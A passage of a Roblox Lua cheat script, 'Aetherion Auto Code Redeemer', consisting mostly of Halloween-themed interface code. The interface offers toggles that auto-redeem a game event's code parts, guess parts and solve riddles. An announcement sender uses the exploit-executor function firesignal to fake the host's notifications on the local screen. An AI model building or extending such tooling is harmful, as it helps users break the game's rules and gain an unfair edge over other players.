        math.sqrt(dx * dx + dy * dy), thickness or 1, color, nil, z, alpha,
        math.deg(math.atan2(dy, dx)))
    line.AnchorPoint = Vector2.new(0.5, 0.5)
    return line
end

function Halloween.icon(parent, kind, position, pixels, z, tint)
    z = z or 1
    local holder = make("Frame", parent, {Name = "halloween_" .. kind,
        Position = position, Size = UDim2.fromOffset(pixels, pixels),
        BackgroundTransparency = 1, Active = false, Selectable = false, ZIndex = z})
    local canvas = make("Frame", holder, {Name = "drawing", Size = UDim2.fromOffset(48, 48),
        BackgroundTransparency = 1, Active = false, Selectable = false, ZIndex = z})
    make("UIScale", canvas, {Scale = pixels / 48})
    local function part(name, x, y, w, h, color, radius, alpha, rotation)
        return Halloween.shape(canvas, name, x, y, w, h, color, radius, z, alpha, rotation)
    end
    local function line(name, x1, y1, x2, y2, color, alpha, thickness)
        return Halloween.line(canvas, name, x1, y1, x2, y2, color, z, alpha, thickness)
    end
    if kind == "spider" then
        local spider = tint or Halloween.red
        for side = -1, 1, 2 do
            for leg = 0, 3 do
                local x, y = 24 + side * 8, 19 + leg * 4
                line("leg" .. side .. leg .. "a", x, y, 24 + side * 17, y - 6, spider, 0, 2)
                line("leg" .. side .. leg .. "b", 24 + side * 17, y - 6, 24 + side * 21, y + 2, spider, 0, 2)
            end
        end
        part("body", 16, 15, 17, 23, spider, 9)
        part("head", 18, 9, 13, 13, spider, 7)
        part("left_eye", 21, 14, 2, 3, Halloween.highlight, 1)
        part("right_eye", 26, 14, 2, 3, Halloween.highlight, 1)
    end
    return holder
end

function Halloween.web(parent, right, width, height, z, alpha)
    local web = make("Frame", parent, {Name = right and "halloween_right_cobweb" or "halloween_left_cobweb",
        Position = right and UDim2.new(1, -width, 0, 0) or UDim2.fromOffset(0, 0),
        Size = UDim2.fromOffset(width, height), BackgroundTransparency = 1,
        Active = false, Selectable = false, ZIndex = z or 1})
    local rays = {{1, 0.1}, {0.96, 0.38}, {0.76, 0.72}, {0.4, 0.94}, {0.08, 1}}
    local function x(value) return right and width - value or value end
    for index, ray in ipairs(rays) do
        Halloween.line(web, "ray" .. index, x(0), 0, x(width * ray[1]), height * ray[2],
            Halloween.muted, z, alpha or 0.66)
    end
    for ring = 1, 4 do
        local factor = ring / 4
        for index = 1, #rays - 1 do
            local a, b = rays[index], rays[index + 1]
            Halloween.line(web, "silk" .. ring .. "_" .. index,
                x(width * a[1] * factor), height * a[2] * factor,
                x(width * b[1] * factor), height * b[2] * factor,
                Halloween.muted, z, alpha or 0.66)
        end
    end
    return web
end

function Halloween.decorateWindow(surface, compact)
    -- Corner webs stay in the header; content and controls have no background ornaments.
    local layer = make("Frame", surface, {Name = "halloween_scenery", Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1, Active = false, Selectable = false, ClipsDescendants = true, ZIndex = 1})
    Halloween.web(layer, false, 55, compact and 52 or 60, 1, 0.8)
    Halloween.web(layer, true, compact and 66 or 74, compact and 52 or 60, 1, 0.76)
    return layer
end

function Halloween.ornamentRow(parent, name, position, pixels, kinds, right, z)
    local gap, width = 6, #kinds * pixels + math.max(0, #kinds - 1) * 6
    local row = make("Frame", parent, {Name = name, Position = position,
        AnchorPoint = right and Vector2.new(1, 0) or Vector2.zero,
        Size = UDim2.fromOffset(width, pixels), BackgroundTransparency = 1,
        Active = false, Selectable = false, ZIndex = z or 1})
    for index, kind in ipairs(kinds) do
        Halloween.icon(row, kind, UDim2.fromOffset((index - 1) * (pixels + gap), 0), pixels, z)
    end
    return row
end

function Halloween.decorateCard(frame)
    make("UIGradient", frame, {Rotation = 100, Color = ColorSequence.new(
        Color3.fromRGB(255, 235, 220), Color3.fromRGB(183, 143, 208))})
    local seam = make("Frame", frame, {Name = "halloween_candle_seam", Position = UDim2.fromOffset(0, 14),
        Size = UDim2.new(0, 2, 1, -28), BackgroundColor3 = Halloween.accent,
        BackgroundTransparency = 0.26, BorderSizePixel = 0, Active = false, Selectable = false})
    make("UICorner", seam, {CornerRadius = UDim.new(0, 2)})
end

function Halloween.knobFace(knob)
    local z = knob.ZIndex + 1
    local face = make("Frame", knob, {Name = "halloween_lantern_face", Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1, Active = false, Selectable = false, ZIndex = z})
    for index, x in ipairs({0.23, 0.59}) do
        make("Frame", face, {Name = "eye", Position = UDim2.fromScale(x, 0.26),
            Size = UDim2.fromScale(0.21, 0.17), Rotation = index == 1 and 28 or -28,
            BackgroundColor3 = Halloween.background, BorderSizePixel = 0, ZIndex = z,
            Active = false, Selectable = false})
    end
    local mouth = make("Frame", face, {Name = "grin", Position = UDim2.fromScale(0.22, 0.53),
        Size = UDim2.fromScale(0.58, 0.3), BackgroundColor3 = Halloween.background,
        BorderSizePixel = 0, ZIndex = z, Active = false, Selectable = false})
    make("UICorner", mouth, {CornerRadius = UDim.new(0.5, 0)})
    for index, x in ipairs({0.33, 0.61}) do
        make("Frame", face, {Name = "fang" .. index, Position = UDim2.fromScale(x, 0.51),
            Size = UDim2.fromScale(0.12, 0.17), BackgroundColor3 = Halloween.white,
            BorderSizePixel = 0, ZIndex = z + 1, Active = false, Selectable = false})
    end
end
local accent, highlight, muted = Halloween.accent, Halloween.highlight, Halloween.muted
local white, cardColor, fieldColor = Halloween.white, Halloween.card, Halloween.field
local function mobileLayout()
    return Input.TouchEnabled and not Input.KeyboardEnabled
end
local function fitScale(width, height, area)
    local limit = mobileLayout() and 0.76 or 1
    return math.min(limit, math.max(0.1, (area.X - 24) / width), math.max(0.1, (area.Y - 24) / height))
end
local function round(object, radius) make("UICorner", object, {CornerRadius = UDim.new(0, radius)}) end
local function stroke(object, color, alpha)
    return make("UIStroke", object, {Color = color, Transparency = alpha or 0.7, Thickness = 1})
end
local function text(parent, name, value, position, size, fontSize, color, bold)
    return make("TextLabel", parent, {Name = name, Text = value, Position = position, Size = size,
        Font = bold and Enum.Font.GothamMedium or Enum.Font.Gotham, TextSize = fontSize,
        TextColor3 = color or white, BackgroundTransparency = 1, TextXAlignment = Enum.TextXAlignment.Left,
        TextTruncate = Enum.TextTruncate.AtEnd})
end
local function button(parent, name, label, position, size)
    local b = make("TextButton", parent, {Name = name, Text = label, Position = position, Size = size,
        Font = Enum.Font.GothamMedium, TextSize = 14, TextColor3 = highlight, BackgroundColor3 = accent,
        BackgroundTransparency = 0.88, AutoButtonColor = false, BorderSizePixel = 0})
    round(b, 11)
    local outline = stroke(b, accent, 0.58)
    make("UIGradient", b, {Rotation = 110, Color = ColorSequence.new(Halloween.highlight, Halloween.accent)})
    connect(b.MouseEnter, function() animate(outline, {Transparency = 0.2}) end)
    connect(b.MouseLeave, function() animate(outline, {Transparency = 0.58}) end)
    connect(b.MouseEnter, function() animate(b, {BackgroundTransparency = 0.72}) end)
    connect(b.MouseLeave, function() animate(b, {BackgroundTransparency = 0.88}) end)
    return b
end

gui = make("ScreenGui", playerGui, {Name = GUI_NAME, ResetOnSpawn = false, IgnoreGuiInset = false,
    DisplayOrder = 90, ZIndexBehavior = Enum.ZIndexBehavior.Sibling})
state.gui = gui
gui:SetAttribute("theme", "Halloween")
local root = make("Frame", gui, {Name = "safe_area", Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1})
local shadow = make("Frame", root, {Name = "shadow", BackgroundColor3 = Color3.new(0, 0, 0),
    BackgroundTransparency = 0.65, BorderSizePixel = 0, ZIndex = 0})
round(shadow, 24)
local shadowScale = make("UIScale", shadow, {Scale = 1})
local panel = make("CanvasGroup", root, {Name = "panel", Size = UDim2.fromOffset(state.width, state.height),
    BackgroundColor3 = Halloween.background, BackgroundTransparency = 1,
    BorderSizePixel = 0, GroupTransparency = 1})
round(panel, 24)
local panelStroke = stroke(panel, accent, 0.38)
local surface = make("Frame", panel, {Name = "surface", Size = UDim2.fromScale(1, 1), ZIndex = 0,
    BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = 0, BorderSizePixel = 0})
round(surface, 24)
make("UIGradient", surface, {Rotation = 115, Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0, Halloween.surfaceTop),
    ColorSequenceKeypoint.new(1, Halloween.surfaceBottom),
})})
Halloween.decorateWindow(surface, false)
local scale = make("UIScale", panel, {Name = "ui_scale", Scale = 1})
local sheen = make("Frame", panel, {Name = "sheen", Size = UDim2.new(1, -50, 0, 1),
    Position = UDim2.fromOffset(25, 0), BackgroundColor3 = highlight, BackgroundTransparency = 0.4, BorderSizePixel = 0})
make("UIGradient", sheen, {Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1),
    NumberSequenceKeypoint.new(0.5, 0), NumberSequenceKeypoint.new(1, 1)})})
local header = make("Frame", panel, {Name = "header", Size = UDim2.new(1, -108, 0, 78), BackgroundTransparency = 1, Active = true})
local profile = make("CanvasGroup", panel, {Name = "profile", Position = UDim2.new(0, 24, 1, -65),
    Size = UDim2.new(1, -48, 0, 48), BackgroundTransparency = 1})
make("Frame", profile, {Position = UDim2.fromOffset(0, -8), Size = UDim2.new(1, 0, 0, 1),
    BackgroundColor3 = accent, BackgroundTransparency = 0.83, BorderSizePixel = 0})
local avatar = make("ImageLabel", profile, {Name = "avatar", Position = UDim2.fromOffset(0, 6),
    Size = UDim2.fromOffset(38, 38), BackgroundColor3 = Halloween.off,
    BackgroundTransparency = 0.35, Image = "", BorderSizePixel = 0})
round(avatar, 14) stroke(avatar, accent, 0.6)
local title = text(header, "title", "Aetherion Auto Code Redeemer", UDim2.fromOffset(24, 26),
    UDim2.new(1, -24, 0, 26), 18, white, true)
title.TextScaled = true
make("UITextSizeConstraint", title, {MinTextSize = 14, MaxTextSize = 18})
local display = text(profile, "display_name", player.DisplayName, UDim2.fromOffset(52, 13),
    UDim2.new(1, -52, 0, 24), 14, white, true)
local expand = button(panel, "expand", "−", UDim2.new(1, -94, 0, 28), UDim2.fromOffset(32, 32))
local close = button(panel, "close", "×", UDim2.new(1, -54, 0, 28), UDim2.fromOffset(32, 32))
expand.TextSize, close.TextSize = 22, 23
local content = make("CanvasGroup", panel, {Name = "content", Position = UDim2.fromOffset(22, 82),
    Size = UDim2.new(1, -44, 1, -166), BackgroundTransparency = 1})
local function card(name, y, h)
    local frame = make("Frame", content, {Name = name, Position = UDim2.fromOffset(0, y),
        Size = UDim2.new(1, 0, 0, h), BackgroundColor3 = cardColor,
        BackgroundTransparency = 0.12, BorderSizePixel = 0})
    round(frame, 16) stroke(frame, Halloween.purple, 0.64)
    Halloween.decorateCard(frame)
    return frame
end
local toggles = {}
local function toggle(parent, name, label, hint, y, getter, setter)
    local row = make("Frame", parent, {Name = name, Position = UDim2.fromOffset(0, y),
        Size = UDim2.new(1, 0, 0, 56), BackgroundTransparency = 1})
    text(row, "label", label, UDim2.fromOffset(16, 16), UDim2.new(1, -100, 0, 24), 14, white, true)
    local switch = make("TextButton", row, {Name = "switch", Text = "", Position = UDim2.new(1, -65, 0, 15),
        Size = UDim2.fromOffset(48, 26), BackgroundColor3 = Halloween.off,
        BackgroundTransparency = 0.15, AutoButtonColor = false, BorderSizePixel = 0})
    round(switch, 13)
    local outline = stroke(switch, accent, 0.76)
    connect(switch.MouseEnter, function() animate(outline, {Transparency = 0.3}) end)
    connect(switch.MouseLeave, function() animate(outline, {Transparency = 0.76}) end)
    local knob = make("Frame", switch, {Name = "knob", Position = UDim2.fromOffset(4, 4),
        Size = UDim2.fromOffset(18, 18), BackgroundColor3 = muted, BorderSizePixel = 0})
    round(knob, 9)
    Halloween.knobFace(knob)
    local last
    local function update()
        local on = getter()
        if last == on then return end
        last = on
        switch:SetAttribute("on", on)
        animate(switch, {BackgroundColor3 = on and accent or Halloween.off, BackgroundTransparency = 0.15})
        animate(knob, {Position = UDim2.fromOffset(on and 26 or 4, 4), BackgroundColor3 = on and white or muted})
    end
    connect(switch.Activated, function()
        setter(not getter())
        if state.persistSettings then state.persistSettings() end
    end)
    table.insert(toggles, update)
    return row
end
local switches = card("automation", 0, 224)
toggle(switches, "auto_redeem", "Auto Redeem", "listen for Sammy's code parts", 0,
    function() return engine and engine.enabled or false end,
    function(v) engine:setEnabled(v) if v then ensureSetup() end end)
make("Frame", switches, {Position = UDim2.fromOffset(16, 56), Size = UDim2.new(1, -32, 0, 1),
    BackgroundColor3 = accent, BackgroundTransparency = 0.9, BorderSizePixel = 0})
toggle(switches, "auto_part_guesser", "Auto Part Guesser", "", 56,
    function() return engine and engine.guess or false end, function(v) engine:setGuess(v) end)
make("Frame", switches, {Position = UDim2.fromOffset(16, 112), Size = UDim2.new(1, -32, 0, 1),
    BackgroundColor3 = accent, BackgroundTransparency = 0.9, BorderSizePixel = 0})
toggle(switches, "ai_riddle_solver", "AI Riddle Solver", "answers known Sammy riddles", 112,
    function() return riddleSolver and riddleSolver.enabled or false end,
    function(v)
        if engine.autoMode then engine:setAutoMode(false) end
        if state.syncAutoSolver then state.syncAutoSolver() end
        riddleSolver:setEnabled(v, true)
        state.riddleBeforeAuto = v
        if v then ensureSetup() end
    end)
make("Frame", switches, {Position = UDim2.fromOffset(16, 168), Size = UDim2.new(1, -32, 0, 1),
    BackgroundColor3 = accent, BackgroundTransparency = 0.9, BorderSizePixel = 0})
toggle(switches, "auto_mode", "Auto Mode", "", 168,
    function() return engine and engine.autoMode or false end,
    function(v)
        if v and not engine.autoMode then state.riddleBeforeAuto = riddleSolver.enabled end
        engine:setAutoMode(v)
        if state.syncAutoSolver then state.syncAutoSolver() end
        if v then ensureSetup() end
    end)
local partsCard = card("parts", 236, 106)
toggle(partsCard, "parts_mode", "Parts Mode", "wait for an exact number of parts", 0,
    function() return engine and engine.partsMode or false end, function(v) engine:setPartsMode(v) end)
local countHint = text(partsCard, "parts_label", "Parts", UDim2.fromOffset(16, 68),
    UDim2.new(1, -180, 0, 22), 11, muted)
local minus = button(partsCard, "minus", "−", UDim2.new(1, -134, 0, 63), UDim2.fromOffset(30, 30))
local amount = text(partsCard, "amount", "3", UDim2.new(1, -98, 0, 63), UDim2.fromOffset(40, 30), 15, highlight, true)
amount.TextXAlignment = Enum.TextXAlignment.Center
local plus = button(partsCard, "plus", "+", UDim2.new(1, -52, 0, 63), UDim2.fromOffset(30, 30))
connect(minus.Activated, function() engine:setAmount(engine.amount - 1) end)
connect(plus.Activated, function() engine:setAmount(engine.amount + 1) end)
local statusCard = card("status", 354, 98)
statusCard.Size = UDim2.new(1, 0, 0, 98)
local dot = make("Frame", statusCard, {Name = "dot", Position = UDim2.fromOffset(16, 20), Size = UDim2.fromOffset(6, 6),
    BackgroundColor3 = muted, BorderSizePixel = 0})
round(dot, 3)
local statusLabel = text(statusCard, "message", "Connecting To Game...", UDim2.fromOffset(30, 12),
    UDim2.new(1, -156, 0, 22), 12, white)
local progressCount = text(statusCard, "progress_count", "0 / 3 Parts", UDim2.new(1, -124, 0, 12),
    UDim2.fromOffset(108, 22), 11, highlight, true)
progressCount.TextXAlignment = Enum.TextXAlignment.Right
local codePreview = make("Frame", statusCard, {Name = "collected_preview", Position = UDim2.fromOffset(16, 42),
    Size = UDim2.new(1, -32, 0, 30), BackgroundColor3 = fieldColor,
    BackgroundTransparency = 0.22, BorderSizePixel = 0})
round(codePreview, 8) stroke(codePreview, accent, 0.83)
local preview = text(codePreview, "preview", "Waiting For Parts...", UDim2.fromOffset(12, 0),
    UDim2.new(1, -24, 1, 0), 14, highlight, true)
preview.Font = Enum.Font.Code
local progressTrack = make("Frame", statusCard, {Name = "progress_track", Position = UDim2.fromOffset(16, 82),
    Size = UDim2.new(1, -32, 0, 4), BackgroundColor3 = Halloween.off,
    BackgroundTransparency = 0.68, BorderSizePixel = 0, ClipsDescendants = true})
round(progressTrack, 2)
local progressFill = make("Frame", progressTrack, {Name = "fill", Size = UDim2.fromScale(0, 1),
    BackgroundColor3 = Halloween.accent, BackgroundTransparency = 0.18, BorderSizePixel = 0})
round(progressFill, 2)
progressFill.BackgroundColor3 = Color3.new(1, 1, 1)
make("UIGradient", progressFill, {Color = ColorSequence.new(Halloween.purple, Halloween.accent)})
local lastProgress, lastPartsRevision, lastProgressMode = -1, -1, nil
local clear = button(content, "clear", "Clear", UDim2.new(0, 6, 1, -74), UDim2.new(1 / 3, -12, 0, 30))
connect(clear.Activated, function()
    state.submissionLedger, state.retypeSafety = {}, false
    engine:clear(true) riddleSolver:clear()
    riddleSolver:setArmed(riddleSolver.enabled and not engine.autoMode)
end)
local senderButton = button(content, "sender", "Sender", UDim2.new(1 / 3, 6, 1, -74), UDim2.new(1 / 3, -12, 0, 30))
local fpsButton = button(content, "fps_boost", "FPS Boost", UDim2.new(2 / 3, 6, 1, -74), UDim2.new(1 / 3, -12, 0, 30))
fpsButton.TextSize = 12

-- Local announcement testing.
local senderShadow = make("Frame", root, {Name = "sender_shadow", Visible = false,
    BackgroundColor3 = Color3.new(0, 0, 0), BackgroundTransparency = 0.65,
    BorderSizePixel = 0, ZIndex = 99})
round(senderShadow, 22)
local senderShadowScale = make("UIScale", senderShadow, {Scale = 1})
local senderWindow = make("CanvasGroup", root, {Name = "announcement_sender", Visible = false,
    Size = UDim2.fromOffset(370, 300), BackgroundColor3 = Halloween.background,
    BackgroundTransparency = 1, BorderSizePixel = 0, ZIndex = 100})
round(senderWindow, 22) stroke(senderWindow, accent, 0.35)
local senderSurface = make("Frame", senderWindow, {Name = "surface", Size = UDim2.fromScale(1, 1), ZIndex = 0,
    BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = 0, BorderSizePixel = 0})
round(senderSurface, 22)
make("UIGradient", senderSurface, {Rotation = 115, Color = ColorSequence.new(
    Halloween.surfaceTop, Halloween.surfaceBottom)})
Halloween.decorateWindow(senderSurface, true)
senderWindow:SetAttribute("theme", "Halloween")
local senderScale = make("UIScale", senderWindow, {Scale = 1})
local senderHeader = make("Frame", senderWindow, {Name = "header", Size = UDim2.new(1, -108, 0, 66),
    BackgroundTransparency = 1, Active = true})
text(senderHeader, "title", "Announcement Sender", UDim2.fromOffset(22, 22), UDim2.new(1, -24, 0, 24), 16, white, true)
local senderExpand = button(senderWindow, "expand", "−", UDim2.new(1, -94, 0, 20), UDim2.fromOffset(32, 32))
senderExpand.TextSize = 22
local senderClose = button(senderWindow, "close", "×", UDim2.new(1, -54, 0, 20), UDim2.fromOffset(32, 32))
senderClose.TextSize = 23
local senderBody = make("CanvasGroup", senderWindow, {Name = "body", Position = UDim2.fromOffset(0, 66),
    Size = UDim2.new(1, 0, 1, -66), BackgroundTransparency = 1})
local announcementBox = make("TextBox", senderBody, {Name = "message", Position = UDim2.fromOffset(22, 10),
    Size = UDim2.new(1, -44, 0, 130), BackgroundColor3 = fieldColor,
    BackgroundTransparency = 0.24, Text = "", PlaceholderText = "Type An Announcement...",
    PlaceholderColor3 = muted, TextColor3 = white, TextSize = 15, Font = Enum.Font.Gotham,
    TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Top,
    TextWrapped = true, MultiLine = true, ClearTextOnFocus = false, BorderSizePixel = 0})
round(announcementBox, 14)
do
    local outline = stroke(announcementBox, Halloween.purple, 0.5)
    connect(announcementBox.Focused, function() animate(outline, {Color = accent, Transparency = 0.18}) end)
    connect(announcementBox.FocusLost, function() animate(outline, {Color = Halloween.purple, Transparency = 0.5}) end)
end
make("UIPadding", announcementBox, {PaddingTop = UDim.new(0, 12), PaddingBottom = UDim.new(0, 12),
    PaddingLeft = UDim.new(0, 12), PaddingRight = UDim.new(0, 12)})
local senderStatus = text(senderBody, "status", "Shown Only On Your Screen", UDim2.fromOffset(23, 149),
    UDim2.new(1, -46, 0, 20), 11, muted)
local send = button(senderBody, "send", "Send", UDim2.new(1, -110, 1, -52), UDim2.fromOffset(88, 32))
for _, item in ipairs({senderWindow, senderShadow, senderBody}) do item:SetAttribute("aetherion_window_animation", true) end
local senderPosition = saved.senderPosition
local senderPointer, senderClosing = nil, false
local senderCollapsed, senderEpoch = saved.senderCollapsed == true, 0
local function fitSender(smooth, duration)
    if state.closing or senderClosing then return end
    local usable = root.AbsoluteSize
    if usable.X < 10 or usable.Y < 10 then return end
    local height = senderCollapsed and 66 or 300
    local factor = fitScale(370, height, usable)
    senderScale.Scale, senderShadowScale.Scale = factor, factor
    if not senderPosition then
        local proposedX = (state.x or 12) + state.width * scale.Scale + 18
        local x = proposedX + 370 * factor + 12 <= usable.X and proposedX or (usable.X - 370 * factor) / 2
        senderPosition = Vector2.new(x, state.y or (usable.Y - 300 * factor) / 2)
    end
    senderPosition = Vector2.new(
        math.clamp(senderPosition.X, 12, math.max(12, usable.X - 370 * factor - 12)),
        math.clamp(senderPosition.Y, 12, math.max(12, usable.Y - height * factor - 12)))
    local position = UDim2.fromOffset(senderPosition.X, senderPosition.Y)
    local size = UDim2.fromOffset(370, height)
    if smooth then animate(senderWindow, {Position = position, Size = size}, duration or 0.12)
    else senderWindow.Position, senderWindow.Size = position, size end
    senderShadow.Visible = senderWindow.Visible
    local shadowPosition = position + UDim2.fromOffset(0, 5)
    if smooth then animate(senderShadow, {Position = shadowPosition, Size = size}, duration or 0.12)
    else senderShadow.Position, senderShadow.Size = shadowPosition, size end
    senderExpand.Text = senderCollapsed and "+" or "−"
    senderWindow:SetAttribute("collapsed", senderCollapsed)
end
connect(senderButton.Activated, function()
    if state.closing then return end
    ensureSetup()
    senderEpoch += 1
    senderClosing = false
    senderWindow.Visible = true
    senderWindow.GroupTransparency = 1
    senderShadow.BackgroundTransparency = 1
    senderBody.Visible, senderBody.GroupTransparency = not senderCollapsed, 0
    fitSender(false)
    animate(senderWindow, {GroupTransparency = 0}, 0.22)
    animate(senderShadow, {BackgroundTransparency = 0.65}, 0.22)
end)
connect(senderClose.Activated, function()
    if senderClosing or state.closing then return end
    senderEpoch += 1
    local version = senderEpoch
    senderClosing = true
    announcementBox:ReleaseFocus()
    senderPointer = nil
    animate(senderWindow, {GroupTransparency = 1, Size = senderWindow.Size - UDim2.fromOffset(12, 12),
        Position = senderWindow.Position + UDim2.fromOffset(6 * senderScale.Scale, 6 * senderScale.Scale)}, 0.22)
    animate(senderShadow, {BackgroundTransparency = 1, Size = senderWindow.Size - UDim2.fromOffset(12, 12),
        Position = senderWindow.Position + UDim2.fromOffset(6 * senderScale.Scale, 6 * senderScale.Scale + 5)}, 0.22)
    after(0.24, function()
        if senderEpoch ~= version then return end
        senderWindow.Visible = false
        senderShadow.Visible = false
        senderClosing = false
        fitSender(false)
    end)
end)
connect(senderExpand.Activated, function()
    if senderClosing or state.closing then return end
    senderEpoch += 1
    local version = senderEpoch
    senderCollapsed = not senderCollapsed
    announcementBox:ReleaseFocus()
    if senderCollapsed then
        animate(senderBody, {GroupTransparency = 1}, 0.12)
        after(0.13, function() if senderEpoch == version then senderBody.Visible = false end end)
    else
        senderBody.Visible, senderBody.GroupTransparency = true, 1
        after(0.12, function()
            if senderEpoch == version then animate(senderBody, {GroupTransparency = 0}, 0.24) end
        end)
    end
    fitSender(true, 0.36)
end)
connect(senderHeader.InputBegan, function(input)
    if senderClosing or state.closing then return end
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        senderPointer = {input = input, start = input.Position, position = senderPosition}
    end
end)
connect(Input.InputChanged, function(input)
    if not senderPointer then return end
    local mouse = senderPointer.input.UserInputType == Enum.UserInputType.MouseButton1
    if (mouse and input.UserInputType ~= Enum.UserInputType.MouseMovement) or (not mouse and input ~= senderPointer.input) then return end
    local delta = input.Position - senderPointer.start
    senderPosition = senderPointer.position + Vector2.new(delta.X, delta.Y)
    fitSender(true)
end)
connect(Input.InputEnded, function(input) if senderPointer and senderPointer.input == input then senderPointer = nil end end)
connect(Input.WindowFocusReleased, function() senderPointer = nil end)
connect(root:GetPropertyChangedSignal("AbsoluteSize"), function() if senderWindow.Visible then fitSender(false) end end)
local sendNumber = 0
connect(send.Activated, function()
    if senderClosing or state.closing then return end
    local message = announcementBox.Text:match("^%s*(.-)%s*$")
    if message == "" then senderStatus.Text = "Type A Message First" return end
    if not notificationRemote or not notificationRemote:IsDescendantOf(ReplicatedStorage) then
        senderStatus.Text = "Announcement Event Unavailable" return
    end
    if type(firesignal) ~= "function" then senderStatus.Text = "Firesignal Is Required" return end
    sendNumber += 1
    local id = "aetherion-local-test:" .. tostring(os.clock()) .. ":" .. sendNumber
    local ok = pcall(firesignal, notificationRemote.OnClientEvent, message, 4, nil, "Top", Config.SammyUserId, id, false)
    senderStatus.Text = ok and "Sent Locally" or "Could Not Send The Local Test"
    if ok then announcementBox.Text = "" end
end)

local riddleSettingsState = saved.riddleSettings or {
    learnFacts = false, fallback = false, fallbackDelay = 0.55,
}
riddleSettingsState.learnFacts = riddleSettingsState.learnFacts == true
riddleSettingsState.fallback = riddleSettingsState.fallback == true
riddleSettingsState.fallbackDelay = math.clamp(tonumber(riddleSettingsState.fallbackDelay) or 0.55, 0, 1)
local toolRows = {}
local updateToolRows
local toolWindows = {}
local function makeToolWindow(name, title, size)
    local windowShadow = make("Frame", root, {Name = name .. "_shadow", Visible = false,
        BackgroundColor3 = Color3.new(0, 0, 0), BackgroundTransparency = 0.65,
        BorderSizePixel = 0, ZIndex = 119})
    round(windowShadow, 24)
    local shadowScale = make("UIScale", windowShadow, {Scale = 1})
    local window = make("CanvasGroup", root, {Name = name, Visible = false,
        Size = UDim2.fromOffset(size.X, size.Y), BackgroundColor3 = Halloween.background,
        BackgroundTransparency = 1, GroupTransparency = 1, BorderSizePixel = 0, ZIndex = 120})
    round(window, 24) stroke(window, accent, 0.38)
    local surface = make("Frame", window, {Name = "surface", Size = UDim2.fromScale(1, 1),
        BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = 0,
        BorderSizePixel = 0, ZIndex = 0})
    round(surface, 24)
    make("UIGradient", surface, {Rotation = 115, Color = ColorSequence.new(
        Halloween.surfaceTop, Halloween.surfaceBottom)})
    Halloween.decorateWindow(surface, true)
    window:SetAttribute("theme", "Halloween")
    local header = make("Frame", window, {Name = "header", Size = UDim2.new(1, -108, 0, 62),
        BackgroundTransparency = 1, Active = true, ZIndex = 121})
    text(header, "title", title, UDim2.fromOffset(30, 19), UDim2.new(1, -40, 0, 24), 16, white, true)
    local collapseButton = button(window, "expand", "−", UDim2.new(1, -90, 0, 15), UDim2.fromOffset(32, 32))
    collapseButton.ZIndex = 122 collapseButton.TextSize = 22
    local closeButton = button(window, "close", "×", UDim2.new(1, -50, 0, 15), UDim2.fromOffset(32, 32))
    closeButton.ZIndex = 122 closeButton.TextSize = 22
    local body = make("CanvasGroup", window, {Name = "body", Position = UDim2.fromOffset(18, 62),
        Size = UDim2.new(1, -36, 1, -74), BackgroundTransparency = 1, ZIndex = 121})
    for _, item in ipairs({window, windowShadow, body}) do item:SetAttribute("aetherion_window_animation", true) end
    local windowScale = make("UIScale", window, {Scale = 1})
    local position, pointer, closing, collapsed, epoch = nil, nil, false, false, 0
    local function hide()
        epoch += 1
        closing, pointer = false, nil
        window.Visible, windowShadow.Visible = false, false
    end
    toolWindows[#toolWindows + 1] = {window = window, shadow = windowShadow, hide = hide}
    local function place(smooth, duration)
        local area = root.AbsoluteSize
        if area.X < 10 or area.Y < 10 then return end
        local height = collapsed and 62 or size.Y
        local factor = fitScale(size.X, height, area)
        windowScale.Scale, shadowScale.Scale = factor, factor
        position = position or Vector2.new((area.X - size.X * factor) / 2, (area.Y - size.Y * factor) / 2)
        position = Vector2.new(math.clamp(position.X, 12, math.max(12, area.X - size.X * factor - 12)),
            math.clamp(position.Y, 12, math.max(12, area.Y - height * factor - 12)))
        local at, dimensions = UDim2.fromOffset(position.X, position.Y), UDim2.fromOffset(size.X, height)
        if smooth then
            animate(window, {Position = at, Size = dimensions}, duration or 0.12)
            animate(windowShadow, {Position = at + UDim2.fromOffset(0, 5), Size = dimensions}, duration or 0.12)
        else
            window.Position, window.Size = at, dimensions
            windowShadow.Position, windowShadow.Size = at + UDim2.fromOffset(0, 5), dimensions
        end
        collapseButton.Text = collapsed and "+" or "−"
        window:SetAttribute("collapsed", collapsed)
    end
    local function open()
        if state.closing then return end
        for _, other in ipairs(toolWindows) do
            if other.window ~= window then other.hide() end
        end
        epoch += 1 closing, pointer = false, nil
        local bodyTween = state.tweens[body]
        if bodyTween then bodyTween:Cancel() state.tweens[body] = nil end
        window.Visible, windowShadow.Visible = true, true
        body.Visible, body.GroupTransparency = not collapsed, 0
        place(false)
        local dimensions, at = window.Size, window.Position
        window.Size, window.Position = dimensions - UDim2.fromOffset(12, 12), at + UDim2.fromOffset(6 * windowScale.Scale, 6 * windowScale.Scale)
        window.GroupTransparency, windowShadow.BackgroundTransparency = 1, 1
        animate(window, {GroupTransparency = 0, Position = at, Size = dimensions}, 0.24)
        animate(windowShadow, {BackgroundTransparency = 0.65}, 0.24)
        updateToolRows()
    end
    local function close()
        if closing or not window.Visible then return end
        epoch += 1 local version = epoch closing, pointer = true, nil
        for _, box in ipairs(body:QueryDescendants("TextBox")) do box:ReleaseFocus() end
        animate(window, {GroupTransparency = 1, Size = window.Size - UDim2.fromOffset(12, 12),
            Position = window.Position + UDim2.fromOffset(6 * windowScale.Scale, 6 * windowScale.Scale)}, 0.22)
        animate(windowShadow, {BackgroundTransparency = 1}, 0.22)
        after(0.24, function()
            if version ~= epoch then return end
            window.Visible, windowShadow.Visible, closing = false, false, false
            place(false)
        end)
    end
    connect(closeButton.Activated, close)
    connect(collapseButton.Activated, function()
        if closing or state.closing then return end
        window.GroupTransparency, windowShadow.BackgroundTransparency = 0, 0.65
        epoch += 1 local version = epoch collapsed = not collapsed
        if collapsed then
            animate(body, {GroupTransparency = 1}, 0.12)
            after(0.13, function() if version == epoch then body.Visible = false end end)
        else
            body.Visible, body.GroupTransparency = true, 1
